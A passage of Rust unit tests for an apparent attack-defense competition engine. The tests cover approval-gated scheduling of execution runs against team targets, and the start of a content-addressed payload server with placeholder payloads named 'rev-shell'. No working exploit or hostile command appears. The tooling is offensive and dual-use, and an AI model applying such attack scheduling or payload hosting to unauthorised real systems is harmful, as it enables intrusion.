    write_pipe(&env, &simple_exec_pipe("p-e", "重置反打"));

    engine
        .plan_save(mk_plan("pl-e", &["s-e1", "s-e2"]))
        .unwrap();
    engine.plan_approve("pl-e", "考核员").unwrap();

    let mut s1 = mk_sched(
        "s-e1",
        crate::model::sched_kind::EVENT_RESET,
        "pl-e",
        "p-e",
        &eid,
        std::slice::from_ref(&t1.target_id),
    );
    s1.cooldown_secs = 0; // 无冷却——每次重置都入队
    engine.schedule_save(s1).unwrap();
    engine.schedule_enable("s-e1").unwrap();

    let mut s2 = mk_sched(
        "s-e2",
        crate::model::sched_kind::EVENT_RESET,
        "pl-e",
        "p-e",
        &eid,
        std::slice::from_ref(&t2.target_id),
    );
    s2.cooldown_secs = 3600;
    engine.schedule_save(s2).unwrap();
    engine.schedule_enable("s-e2").unwrap();

    // 未启用的同型调度不入队。
    let s_off = mk_sched(
        "s-off",
        crate::model::sched_kind::EVENT_RESET,
        "pl-e",
        "p-e",
        &eid,
        std::slice::from_ref(&t1.target_id),
    );
    engine.schedule_save(s_off).unwrap();

    // 入队：目标覆盖 + 去重（已入队不重复）。
    engine.sched_on_reset(&t2.target_id); // 命中 s-e2
    engine.sched_on_reset(&t1.target_id); // 命中 s-e1
    engine.sched_on_reset(&t1.target_id); // s-e1 已在队
    assert_eq!(engine.sched_pending.lock().len(), 2, "去重 + 未启用不入队");

    // tick 出队 → 统一过闸发车。
    engine.sched_tick();
    let fired = fired_events(&env, crate::model::event_type::SCHED_FIRED);
    assert_eq!(fired.len(), 2);
    assert!(
        fired.iter().all(|e| e["payload"]["round"].is_null()),
        "事件型无轮次标记"
    );

    // 冷却窗：s-e2 刚发 3600s 冷却——重置疑似不再入队。
    engine.sched_on_reset(&t2.target_id);
    assert!(engine.sched_pending.lock().is_empty(), "冷却未过不入队");
    engine.sched_tick();
    assert_eq!(
        fired_events(&env, crate::model::event_type::SCHED_FIRED).len(),
        2,
        "冷却窗内不重发"
    );

    // s-e1 冷却 0：重置再次入队再发。
    engine.sched_on_reset(&t1.target_id);
    engine.sched_tick();
    let fired = fired_events(&env, crate::model::event_type::SCHED_FIRED);
    assert_eq!(fired.len(), 3);
    assert_eq!(
        fired
            .iter()
            .filter(|e| e["payload"]["sched_id"] == "s-e1")
            .count(),
        2,
        "零冷却事件型每次重置都打"
    );
    let _ = srv.join().unwrap();
}

#[test]
fn sched_plan_gate_three_arms_and_failure_ledger() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let (url, srv) = spawn_exec_endpoint(1, "OUT gc END".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &url);
    write_pipe(&env, &simple_exec_pipe("p-g", "闸链"));

    let sched = mk_sched(
        "s-g",
        crate::model::sched_kind::INTERVAL,
        "pl-g",
        "p-g",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    engine.schedule_save(sched).unwrap();

    // 闸臂①：挂靠计划不存在。
    let e = engine.schedule_enable("s-g").unwrap_err();
    assert!(e.contains("挂靠计划不存在"), "{e}");
    // 闸臂②：计划在但 proposed。
    engine.plan_save(mk_plan("pl-g", &["other-sched"])).unwrap();
    let e = engine.schedule_enable("s-g").unwrap_err();
    assert!(e.contains("未批准"), "{e}");
    // 闸臂③：approved 但 cover 不含本调度。
    engine.plan_approve("pl-g", "考核员").unwrap();
    let e = engine.schedule_enable("s-g").unwrap_err();
    assert!(e.contains("覆盖面"), "{e}");
    // 三拒路径 enabled 保持 false + tick 不发。
    assert_eq!(
        engine.schedule_list().unwrap()["items"][0]["enabled"],
        false
    );
    engine.sched_tick();
    assert!(fired_events(&env, crate::model::event_type::SCHED_FIRED).is_empty());

    // 正确挂靠：修订出新计划 pl-g2（cover 含 s-g）→ 调度改挂（草稿态可编辑）
    // → enable 过 → 到点发车。
    engine.plan_save(mk_plan("pl-g2", &["s-g"])).unwrap();
    engine.plan_approve("pl-g2", "考核员").unwrap();
    let resched = mk_sched(
        "s-g",
        crate::model::sched_kind::INTERVAL,
        "pl-g2",
        "p-g",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    engine.schedule_save(resched).unwrap();
    engine.schedule_enable("s-g").unwrap();
    *engine.sched_rearm.lock().get_mut("s-g").unwrap() -= 31_000;
    engine.sched_tick();
    let first_fired = engine.schedule_list().unwrap()["items"][0]["last_fired_ms"]
        .as_u64()
        .unwrap();
    assert_eq!(
        fired_events(&env, crate::model::event_type::SCHED_FIRED).len(),
        1
    );

    // 计划撤销后到点：发车点被闸拒——一次性消费、成败同记（不炸 tick /
    // 不发运行实例）。发车后 interval 锚 = max(rearm, last_fired)——回拨锚与
    // 盘上发车账模拟「31s 后的下一个间隔点」（外改 mtime → 缓存失效，下一
    // tick 生效）。
    engine.plan_revoke("pl-g2", "作战变更").unwrap();
    let backdated = first_fired - 31_000;
    let path = env.config_dir.join("schedules.json");
    let mut scheds = read_json(&path);
    scheds["schedules"][0]["last_fired_ms"] = serde_json::json!(backdated);
    std::fs::write(&path, scheds.to_string()).unwrap();
    *engine.sched_rearm.lock().get_mut("s-g").unwrap() -= 31_000;
    engine.sched_tick();
    let failed = fired_events(&env, crate::model::event_type::SCHED_FIRE_FAILED);
    assert_eq!(failed.len(), 1, "失败留痕");
    assert!(
        failed[0]["payload"]["result"]["error"]
            .as_str()
            .unwrap()
            .contains("批准"),
        "{}",
        failed[0]["payload"]["result"]["error"]
    );
    let item = engine.schedule_list().unwrap()["items"][0].clone();
    assert_eq!(item["last_result"]["ok"], false, "失败态回写 last_result");
    assert!(
        item["last_result"]["error"]
            .as_str()
            .unwrap()
            .contains("批准"),
        "{}",
        item["last_result"]["error"]
    );
    let failed_at = item["last_fired_ms"].as_u64().unwrap();
    assert!(
        failed_at >= backdated + 31_000,
        "闸拒也消费发车点——last_fired_ms 记这次尝试时刻（现 {failed_at}，回拨账 {backdated}）"
    );
    // 风暴锁①（账本闸）：发车点已消费——后续 tick 不重复判定（不刷盘不刷事件）。
    engine.sched_tick();
    engine.sched_tick();
    assert_eq!(
        fired_events(&env, crate::model::event_type::SCHED_FIRE_FAILED).len(),
        1,
        "闸拒不逐 tick 重复记账（风暴锁）"
    );
    // 风暴锁②（内存闸——账本回写丢失的兜底）：盘上发车账拨回旧值，内存
    // 重臂面（= 闸拒时刻）仍是下个间隔点的锚。
    scheds["schedules"][0]["last_fired_ms"] = serde_json::json!(backdated);
    std::fs::write(&path, scheds.to_string()).unwrap();
    engine.sched_tick();
    engine.sched_tick();
    assert_eq!(
        fired_events(&env, crate::model::event_type::SCHED_FIRE_FAILED).len(),
        1,
        "账本丢失时内存重臂面兜底（不逐 tick 重判）"
    );
    assert_eq!(engine.pipe_runs().unwrap()["count"], 1, "闸拒不发运行实例");
    let _ = srv.join().unwrap();
}

/// 闸拒消费发车点（round 型——回归锁）：计划撤销而调度仍启用时，到点只
/// 记一次失败（last_round_fired 同轮消费 + last_result 留因），后续 tick
/// 不重复判定；账本回写丢失时由内存挂起（到下轮起点）兜底。修前每个
/// tick 重判 → 逐秒刷 schedules.json + 刷 sched.fire_failed 事件（操作员
/// 「不放心先撤销计划」的实战序列必现）。
#[test]
fn sched_gate_reject_round_consumes_point_no_tick_storm() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    // 零发车段：闸拒先于 pipe_run——入口无需在场。
    let eid = "e-placeholder".to_string();
    write_pipe(&env, &simple_exec_pipe("p-storm", "闸拒风暴锁"));

    // 开赛 90 分钟前锚（1h 轮次——当前第 2 轮）。
    let start = crate::timeutil::now_ms() - 90 * 60_000;
    write_round_profile(&env, &rfc3339_utc(start));

    engine.plan_save(mk_plan("pl-storm", &["s-storm"])).unwrap();
    engine.plan_approve("pl-storm", "考核员").unwrap();
    engine
        .schedule_save(mk_sched(
            "s-storm",
            crate::model::sched_kind::ROUND,
            "pl-storm",
            "p-storm",
            &eid,
            std::slice::from_ref(&t.target_id),
        ))
        .unwrap();
    engine.schedule_enable("s-storm").unwrap();
    // 启用后、首个发车点前撤销计划。
    engine.plan_revoke("pl-storm", "作战变更").unwrap();

    engine.sched_tick();
    let failed = fired_events(&env, crate::model::event_type::SCHED_FIRE_FAILED);
    assert_eq!(failed.len(), 1, "闸拒必须留痕一次");
    assert_eq!(failed[0]["payload"]["round"], 2);
    let item = engine.schedule_list().unwrap()["items"][0].clone();
    assert_eq!(
        item["enabled"], true,
        "闸拒不改启用态（原因进 last_result）"
    );
    assert_eq!(item["last_round_fired"], 2, "闸拒消费本轮发车点");
    assert_eq!(item["last_result"]["ok"], false);
    assert!(
        item["last_result"]["error"]
            .as_str()
            .unwrap()
            .contains("批准")
    );
    assert!(item["last_fired_ms"].as_u64().unwrap() > 0);
    assert!(
        fired_events(&env, crate::model::event_type::SCHED_FIRED).is_empty(),
        "闸拒不发车"
    );

    // 风暴锁①（账本闸）：后续 tick 不重复判定。
    for _ in 0..3 {
        engine.sched_tick();
    }
    assert_eq!(
        fired_events(&env, crate::model::event_type::SCHED_FIRE_FAILED).len(),
        1,
        "闸拒不逐 tick 重复记账（风暴锁）"
    );

    // 风暴锁②（内存闸）：账本回写丢失（盘上运行态拨回「从未到点」）也不
    // 逐 tick 重判——挂起到下轮起点。
    let path = env.config_dir.join("schedules.json");
    let mut scheds = read_json(&path);
    {
        let s0 = scheds["schedules"][0].as_object_mut().unwrap();
        s0.remove("last_round_fired");
        s0.remove("last_fired_ms");
        s0.remove("last_result");
    }
    std::fs::write(&path, scheds.to_string()).unwrap();
    for _ in 0..3 {
        engine.sched_tick();
    }
    assert_eq!(
        fired_events(&env, crate::model::event_type::SCHED_FIRE_FAILED).len(),
        1,
        "账本丢失时内存挂起兜底（不逐 tick 重判）"
    );
    let hold = *engine.sched_rearm.lock().get("s-storm").unwrap();
    // 档案锚点经 RFC3339 秒级落盘（比 start 早 <1s）——挂起点 = 第 3 轮起点。
    let drift = (start + 2 * 3_600_000) - hold;
    assert!(
        drift < 1000,
        "挂起点 = 下轮起点（现 {hold}，距理论值 {drift}ms）"
    );
    assert!(hold > crate::timeutil::now_ms(), "挂起点在未来");

    // 恢复路径：修订出新计划 → 调度改挂 → 重新启用（重臂面归零）→ 发车恢复。
    let (url, srv) = spawn_exec_endpoint(1, "OUT gc END".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &url);
    engine.schedule_disable("s-storm").unwrap();
    engine
        .plan_save(mk_plan("pl-storm2", &["s-storm"]))
        .unwrap();
    engine.plan_approve("pl-storm2", "考核员").unwrap();
    engine
        .schedule_save(mk_sched(
            "s-storm",
            crate::model::sched_kind::ROUND,
            "pl-storm2",
            "p-storm",
            &eid,
            std::slice::from_ref(&t.target_id),
        ))
        .unwrap();
    engine.schedule_enable("s-storm").unwrap();
    engine.sched_tick();
    let fired = fired_events(&env, crate::model::event_type::SCHED_FIRED);
    assert_eq!(fired.len(), 1, "改挂新计划后发车恢复");
    assert_eq!(fired[0]["payload"]["plan_id"], "pl-storm2");
    let run_id = fired[0]["payload"]["result"]["runs"][0]["run_id"]
        .as_str()
        .unwrap()
        .to_string();
    let r = wait_terminal(&engine, &run_id);
    assert_eq!(r["status"], crate::model::pipe_run_status::DONE);
    let _ = srv.join().unwrap();
}

#[test]
fn sched_plan_lifecycle_supersede_revoke_and_validations() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());

    engine.plan_save(mk_plan("pl-a", &["sa"])).unwrap();
    engine.plan_save(mk_plan("pl-b", &["sa", "sb"])).unwrap();
    // 重复 plan_id 拒（修订 = 新计划重新批）。
    let e = engine.plan_save(mk_plan("pl-a", &["sa"])).unwrap_err();
    assert!(e.contains("计划已存在"), "{e}");
    // plan_id 缺席 → 自动生成。
    let auto = engine.plan_save(mk_plan("", &["sc"])).unwrap();
    assert!(
        auto["plan"]["plan_id"]
            .as_str()
            .unwrap()
            .starts_with("plan-"),
        "{}",
        auto["plan"]["plan_id"]
    );

    // operator 空 = 拒（批准留痕署名必填）。
    let e = engine.plan_approve("pl-a", "   ").unwrap_err();
    assert!(e.contains("operator 必填"), "{e}");
    engine.plan_approve("pl-a", "考核员").unwrap();
    // 已批再批 = 拒（仅 proposed 可批）。
    let e = engine.plan_approve("pl-a", "考核员").unwrap_err();
    assert!(e.contains("仅 proposed"), "{e}");

    // 批 pl-b → 覆盖面交集 pl-a 自动撤（superseded_by 留痕）。
    let v = engine.plan_approve("pl-b", "考核员").unwrap();
    assert_eq!(v["superseded"][0], "pl-a");
    let items = engine.plan_list(None).unwrap()["items"]
        .as_array()
        .unwrap()
        .clone();
    let a = items.iter().find(|p| p["plan_id"] == "pl-a").unwrap();
    assert_eq!(a["status"], crate::model::plan_status::REVOKED);
    assert_eq!(a["revoked"]["superseded_by"], "pl-b");
    assert_eq!(
        a["revoked"]["reason"], "被新批准计划覆盖（修订接管）",
        "自动撤留痕语义明示"
    );

    // 撤销理由空 = 拒；revoked 是终态。
    let e = engine.plan_revoke("pl-b", "").unwrap_err();
    assert!(e.contains("reason 必填"), "{e}");
    engine.plan_revoke("pl-b", "行动取消").unwrap();
    let e = engine.plan_approve("pl-b", "考核员").unwrap_err();
    assert!(e.contains("仅 proposed"), "{e}");
    // 不存在的计划批/撤 = 拒。
    assert!(engine.plan_approve("pl-x", "考核员").is_err());
    assert!(engine.plan_revoke("pl-x", "r").is_err());

    // status 过滤 + 非法过滤值。
    assert_eq!(engine.plan_list(None).unwrap()["count"], 3);
    assert_eq!(
        engine
            .plan_list(Some(crate::model::plan_status::APPROVED))
            .unwrap()["count"],
        0
    );
    assert_eq!(
        engine
            .plan_list(Some(crate::model::plan_status::REVOKED))
            .unwrap()["count"],
        2
    );
    assert_eq!(
        engine
            .plan_list(Some(crate::model::plan_status::PROPOSED))
            .unwrap()["count"],
        1
    );
    let e = engine.plan_list(Some("bogus")).unwrap_err();
    assert!(e.contains("status 过滤值非法"), "{e}");

    // 事件留痕：批准/撤销/覆盖自动撤全走 plan.changed。
    let changed = fired_events(&env, crate::model::event_type::PLAN_CHANGED);
    assert_eq!(
        changed
            .iter()
            .filter(|e| e["payload"]["action"] == "approved")
            .count(),
        2
    );
    assert_eq!(
        changed
            .iter()
            .filter(|e| e["payload"]["action"] == "revoked")
            .count(),
        1
    );
}

#[test]
fn sched_save_validate_edit_preserve_and_remove_semantics() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let (url, srv) = spawn_exec_endpoint(1, "OUT gc END".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &url);
    write_pipe(&env, &simple_exec_pipe("p-sv", "保存闸"));
    engine.plan_save(mk_plan("pl-sv", &["s-v"])).unwrap();
    engine.plan_approve("pl-sv", "考核员").unwrap();

    // 保存即校验（validate 同源——非法拒存）。
    let mut s = mk_sched(
        "s-v",
        crate::model::sched_kind::ROUND,
        "pl-sv",
        "p-sv",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    s.enabled = true;
    let e = engine.schedule_save(s).unwrap_err();
    assert!(e.contains("enabled 必须为 false"), "{e}");
    let s = mk_sched(
        "s-v",
        "cron",
        "pl-sv",
        "p-sv",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    let e = engine.schedule_save(s).unwrap_err();
    assert!(e.contains("kind 必须是"), "{e}");
    let mut s = mk_sched(
        "s-v",
        crate::model::sched_kind::INTERVAL,
        "pl-sv",
        "p-sv",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    s.interval_secs = 5;
    let e = engine.schedule_save(s).unwrap_err();
    assert!(e.contains("interval_secs 越域"), "{e}");
    let mut s = mk_sched(
        "s-v",
        crate::model::sched_kind::ROUND,
        "pl-sv",
        "p-sv",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    s.round_offset_secs = crate::model::SCHED_OFFSET_MAX_SECS + 1;
    let e = engine.schedule_save(s).unwrap_err();
    assert!(e.contains("round_offset_secs 越域"), "{e}");
    let mut s = mk_sched(
        "s-v",
        crate::model::sched_kind::EVENT_RESET,
        "pl-sv",
        "p-sv",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    s.cooldown_secs = crate::model::SCHED_COOLDOWN_MAX_SECS + 1;
    let e = engine.schedule_save(s).unwrap_err();
    assert!(e.contains("cooldown_secs 越域"), "{e}");

    // 合法保存（enabled 省略 = false 草稿）。
    let sched = mk_sched(
        "s-v",
        crate::model::sched_kind::INTERVAL,
        "pl-sv",
        "p-sv",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    engine.schedule_save(sched).unwrap();
    assert_eq!(
        engine.schedule_list().unwrap()["items"][0]["enabled"],
        false
    );

    // 启用 → 启用中改写/移除拒（运行态改写会撕裂发车记账）。
    engine.schedule_enable("s-v").unwrap();
    let sched2 = mk_sched(
        "s-v",
        crate::model::sched_kind::INTERVAL,
        "pl-sv",
        "p-sv",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    let e = engine.schedule_save(sched2).unwrap_err();
    assert!(e.contains("在启用中"), "{e}");
    let e = engine.schedule_remove("s-v").unwrap_err();
    assert!(e.contains("在启用中"), "{e}");

    // 到点发车 → 发车时刻落账。
    *engine.sched_rearm.lock().get_mut("s-v").unwrap() -= 31_000;
    engine.sched_tick();
    let fired_ms = engine.schedule_list().unwrap()["items"][0]["last_fired_ms"]
        .as_u64()
        .unwrap();

    // 禁用 → 编辑（改名）→ 运行态保留。
    engine.schedule_disable("s-v").unwrap();
    let mut s3 = mk_sched(
        "s-v",
        crate::model::sched_kind::INTERVAL,
        "pl-sv",
        "p-sv",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    s3.title = "改名调度".to_string();
    engine.schedule_save(s3).unwrap();
    let item = engine.schedule_list().unwrap()["items"][0].clone();
    assert_eq!(item["title"], "改名调度");
    assert_eq!(
        item["last_fired_ms"].as_u64(),
        Some(fired_ms),
        "草稿改写不丢史"
    );

    // 移除（已禁用）→ 清单回落。
    engine.schedule_remove("s-v").unwrap();
    assert_eq!(engine.schedule_list().unwrap()["count"], 0);
    // 不存在的调度 enable/disable/remove/run_now 全拒。
    assert!(engine.schedule_enable("s-ghost").is_err());
    assert!(engine.schedule_disable("s-ghost").is_err());
    assert!(engine.schedule_remove("s-ghost").is_err());
    assert!(engine.schedule_run_now("s-ghost").is_err());
    let _ = srv.join().unwrap();
}

/// 装载期条目校验（手编面与工具面同校验——单一真相源）：手编 plans.json /
/// schedules.json 的坏条目诚实拒（静默载入 = 凭证表/调度表被污染不可见；
/// 调度表坏条目曾会被 tick 逐轮无声跳过）；引擎回写的启用中调度（enabled
/// 是盘上常态）装载照常——字段域校验不含草稿闸；tick 对坏表挂起注记可见、
/// 修好后自愈；plan_id 缺省的手编计划被 validate 的裸名闸拦（serde default
/// 只为工具入参省略形态服务，不豁免盘上条目）。
#[test]
fn sched_load_validates_entries_hand_edit_parity() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let eid = "e-x".to_string(); // 装载校验不发车——无端点
    write_pipe(&env, &simple_exec_pipe("p-lv", "装载校验"));
    engine.plan_save(mk_plan("pl-lv", &["s-lv"])).unwrap();
    engine.plan_approve("pl-lv", "考核员").unwrap();
    engine
        .schedule_save(mk_sched(
            "s-lv",
            crate::model::sched_kind::INTERVAL,
            "pl-lv",
            "p-lv",
            &eid,
            std::slice::from_ref(&t.target_id),
        ))
        .unwrap();

    // 引擎回写启用态（盘上常态）+ 手编改名（mtime 变化 → 热重载）→ 装载照常。
    engine.schedule_enable("s-lv").unwrap();
    let path = env.config_dir.join("schedules.json");
    let mut raw = read_json(&path);
    raw["schedules"][0]["title"] = serde_json::json!("手编改名——热重载仍装载");
    std::fs::write(&path, raw.to_string()).unwrap();
    let list = engine.schedule_list().unwrap();
    assert_eq!(list["items"][0]["title"], "手编改名——热重载仍装载");
    assert_eq!(list["items"][0]["enabled"], true, "启用中是盘上常态");

    // 坏条目（坏 kind 词）→ 装载诚实拒（条目级错误点名，不静默降级）。
    let mut raw = read_json(&path);
    raw["schedules"][0]["kind"] = serde_json::json!("weird");
    std::fs::write(&path, raw.to_string()).unwrap();
    let e = engine.schedule_list().unwrap_err();
    assert!(e.contains("调度表条目非法"), "{e}");
    assert!(e.contains("kind 必须是"), "{e}");
    // tick 同拒 → 调度器挂起注记（不炸、可观测）；坏表不缓存——每轮重试仍拒。
    engine.sched_tick();
    let pause = engine.scheduler_projection()["pause"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(pause.contains("调度表装载失败"), "{pause}");
    assert!(engine.schedule_list().is_err(), "坏表不落缓存——持续诚实拒");
    // 修好 → 下轮自愈（挂起注记清）。
    let mut raw = read_json(&path);
    raw["schedules"][0]["kind"] = serde_json::json!(crate::model::sched_kind::INTERVAL);
    std::fs::write(&path, raw.to_string()).unwrap();
    engine.sched_tick();
    assert_eq!(
        engine.scheduler_projection()["pause"],
        serde_json::json!(""),
        "修好后自愈"
    );

    // 计划表坏条目（漏 plan_id——serde default 空串被裸名闸拦在装载口）。
    let ppath = env.config_dir.join("plans.json");
    let mut praw = read_json(&ppath);
    praw["plans"][0]
        .as_object_mut()
        .expect("plans 数组元素")
        .remove("plan_id");
    std::fs::write(&ppath, praw.to_string()).unwrap();
    let e = engine.plan_list(None).unwrap_err();
    assert!(e.contains("计划表条目非法"), "{e}");
    assert!(e.contains("plan_id 非法"), "{e}");

    // 计划表坏条目（词表外 status——手编伪造态诚实拒，不进状态机）。
    let mut praw = read_json(&ppath);
    praw["plans"][0]["plan_id"] = serde_json::json!("pl-lv");
    praw["plans"][0]["status"] = serde_json::json!("Approved");
    std::fs::write(&ppath, praw.to_string()).unwrap();
    let e = engine.plan_list(None).unwrap_err();
    assert!(e.contains("status 必须是"), "{e}");

    // 修好 → 恢复。
    let mut praw = read_json(&ppath);
    praw["plans"][0]["status"] = serde_json::json!(crate::model::plan_status::APPROVED);
    std::fs::write(&ppath, praw.to_string()).unwrap();
    assert_eq!(engine.plan_list(None).unwrap()["count"], 1);
}

#[test]
fn sched_dataset_archive_invalidates_plans_and_schedules() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    // 本测试零发车（归档后调度禁用）——不拉 HTTP 端点；entry 占位串仅过
    // schedule_enable 的契约预检（预检只查契约在场，不查入口实存）。
    let eid = "e-placeholder".to_string();
    write_pipe(&env, &simple_exec_pipe("p-inv", "赛后停臂"));

    engine.plan_save(mk_plan("pl-inv", &["s-inv"])).unwrap();
    engine.plan_approve("pl-inv", "考核员").unwrap();
    let sched = mk_sched(
        "s-inv",
        crate::model::sched_kind::INTERVAL,
        "pl-inv",
        "p-inv",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    engine.schedule_save(sched).unwrap();
    engine.schedule_enable("s-inv").unwrap();

    // idle 态归档诚实拒（数据集生命周期前置——先进 live）。
    assert!(engine.dataset_archive().is_err());
    engine.dataset_init(Some("season-x"), None).unwrap();
    engine.dataset_archive().unwrap();

    // 计划整体失效 + 留痕。
    let plans = engine.plan_list(None).unwrap();
    assert_eq!(plans["count"], 1);
    assert_eq!(
        plans["items"][0]["status"],
        crate::model::plan_status::INVALID
    );
    assert!(
        plans["items"][0]["revoked"]["reason"]
            .as_str()
            .unwrap()
            .contains("数据集归档"),
        "{}",
        plans["items"][0]["revoked"]["reason"]
    );

    // 启用调度全部禁用。
    assert_eq!(
        engine.schedule_list().unwrap()["items"][0]["enabled"],
        false
    );

    // plan.changed archived_invalid 事件恰一条。
    let changed = fired_events(&env, crate::model::event_type::PLAN_CHANGED);
    assert_eq!(
        changed
            .iter()
            .filter(|e| e["payload"]["action"] == "archived_invalid")
            .count(),
        1
    );

    // tick：赛后边界 → 暂停注记；禁用调度不发车。
    engine.sched_tick();
    assert!(
        engine.scheduler_projection()["pause"]
            .as_str()
            .unwrap()
            .contains("赛后"),
        "{}",
        engine.scheduler_projection()["pause"]
    );
    assert!(fired_events(&env, crate::model::event_type::SCHED_FIRED).is_empty());
}

#[test]
fn sched_run_now_manual_dispatch_no_ledger() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let (url, srv) = spawn_exec_endpoint(2, "OUT gc END".to_string());
    let eid = add_exec_entry(&engine, &t.target_id, &url);
    write_pipe(&env, &simple_exec_pipe("p-m", "手动发车"));

    // 开赛 90 分钟前锚（自动发车点已过——手动路径不得消费轮次标记）。
    let start = crate::timeutil::now_ms() - 90 * 60_000;
    write_round_profile(&env, &rfc3339_utc(start));

    engine.plan_save(mk_plan("pl-m", &["s-m"])).unwrap();
    engine.plan_approve("pl-m", "考核员").unwrap();
    let sched = mk_sched(
        "s-m",
        crate::model::sched_kind::ROUND,
        "pl-m",
        "p-m",
        &eid,
        std::slice::from_ref(&t.target_id),
    );
    engine.schedule_save(sched).unwrap();
    engine.schedule_enable("s-m").unwrap();
    assert_eq!(
        engine.schedule_list().unwrap()["items"][0]["last_fired_ms"],
        serde_json::Value::Null
    );

    // 手动立即发车：操作员意志即授权（不查计划闸——此刻计划已批，为对照
    // 手动路径的独立性；超计划动作照走宿主逐发审批）。
    let v = engine.schedule_run_now("s-m").unwrap();
    let run_id = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    let r = wait_terminal(&engine, &run_id);
    assert_eq!(r["status"], crate::model::pipe_run_status::DONE);

    // 手动不占发车记账：last_* 仍全空 + 无调度事件。
    let item = engine.schedule_list().unwrap()["items"][0].clone();
    assert_eq!(item["last_fired_ms"], serde_json::Value::Null);
    assert_eq!(item["last_round_fired"], serde_json::Value::Null);
    assert_eq!(item["last_result"], serde_json::Value::Null);
    assert!(fired_events(&env, crate::model::event_type::SCHED_FIRED).is_empty());
    assert!(fired_events(&env, crate::model::event_type::SCHED_FIRE_FAILED).is_empty());

    // 随后自动 tick：轮次标记独立推进（第 2 轮首发）。
    engine.sched_tick();
    let item = engine.schedule_list().unwrap()["items"][0].clone();
    assert_eq!(item["last_round_fired"], 2);
    assert!(item["last_fired_ms"].as_u64().unwrap() > 0);
    assert_eq!(
        fired_events(&env, crate::model::event_type::SCHED_FIRED).len(),
        1,
        "手动与自动分开记账"
    );
    let _ = srv.join().unwrap();
}

// ---------------------------------------------------------------------------
// 批次 D：载荷分发 + 本地脚本缝 + 情报库
// ---------------------------------------------------------------------------

/// base64 编码辅助（载荷入库用）。
fn b64(content: &[u8]) -> String {
    use base64::Engine as _;
    base64::engine::general_purpose::STANDARD.encode(content)
}

/// 情报条目构造（JSON → IntelEntry 反序列化——工具面同口径）。
fn mk_intel(v: &serde_json::Value) -> crate::model::IntelEntry {
    serde_json::from_value(v.clone()).unwrap()
}

/// 同步 tick 出监听口（port 0 临时口——status 投影 actual）。
fn tick_listening(engine: &Arc<Engine>) -> u16 {
    engine.payload_server_tick();
    let st = engine.payload_status().unwrap();
    assert!(st["serving"].as_bool().unwrap(), "tick 后应在监听: {st}");
    st["port"].as_u64().unwrap() as u16
}

/// 裸 HTTP GET 请求 + 读全响应（短超时——服务端 5s 读写超时内）。
fn http_get(port: u16, target: &str) -> (u16, Vec<u8>) {
    use std::io::{Read as _, Write as _};
    let mut s = std::net::TcpStream::connect(("127.0.0.1", port)).unwrap();
    s.set_read_timeout(Some(Duration::from_secs(3))).unwrap();
    write!(
        s,
        "GET {target} HTTP/1.1\r\nHost: t\r\nConnection: close\r\n\r\n"
    )
    .unwrap();
    let mut buf = Vec::new();
    let _ = s.read_to_end(&mut buf);
    let head_end = buf.windows(4).position(|w| w == b"\r\n\r\n").unwrap_or(0);
    let code: u16 = String::from_utf8_lossy(&buf[..head_end])
        .lines()
        .next()
        .and_then(|l| l.split_whitespace().nth(1))
        .and_then(|c| c.parse().ok())
        .unwrap_or(0);
    (code, buf[head_end + 4..].to_vec())
}

/// 客户端线程 + 主线程同步 pump（载荷服务只在 tick 内 accept/处理——客户端
/// 先行连接排队，tick 循环泵到拿到响应；5s 上限防挂死）。
fn pump_get(engine: &Arc<Engine>, port: u16, target: &str) -> (u16, Vec<u8>) {
    let t = target.to_string();
    let h = std::thread::spawn(move || http_get(port, &t));
    let deadline = std::time::Instant::now() + Duration::from_secs(5);
    loop {
        engine.payload_server_tick();
        if h.is_finished() {
            break h.join().unwrap();
        }
        assert!(
            std::time::Instant::now() < deadline,
            "pump_get 5s 未拿到响应: {target}"
        );
        std::thread::sleep(Duration::from_millis(20));
    }
}

#[test]
fn payload_add_list_remove_content_addressing() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());

    // 基本入库：sha256 内容寻址 + blob 落盘 + 清单条目。
    let v = engine
        .payload_add("rev-shell", &b64(b"payload-one"), None, None, None)
        .unwrap();
    let sha1 = v["sha256"].as_str().unwrap().to_string();
    assert_eq!(sha1.len(), 64);
    assert_eq!(v["replaced"], false);
    assert!(
        env.data_dir
            .join("payloads")
            .join("blobs")
            .join(&sha1)
            .is_file(),
        "blob 按 sha256 落盘"
    );

    // 同内容不同 id：blob 共享（第二份入库不新增 blob 文件）。
    engine
        .payload_add("rev-shell2", &b64(b"payload-one"), None, None, None)
        .unwrap();
    let st = engine.payload_status().unwrap();
    assert_eq!(st["blobs"], 2, "两 id 两清单条目");
    assert_eq!(engine.payload_list().unwrap()["count"], 2);

    // 同 id 换内容：幂等覆盖（replaced=true）；旧 blob 仍被 rev-shell2
    // 引用 → 保留（引用计数不误删）。
    let v = engine
        .payload_add("rev-shell", &b64(b"payload-two"), None, None, None)
        .unwrap();
    assert_eq!(v["replaced"], true);
    let sha_two = v["sha256"].as_str().unwrap().to_string();
    assert!(
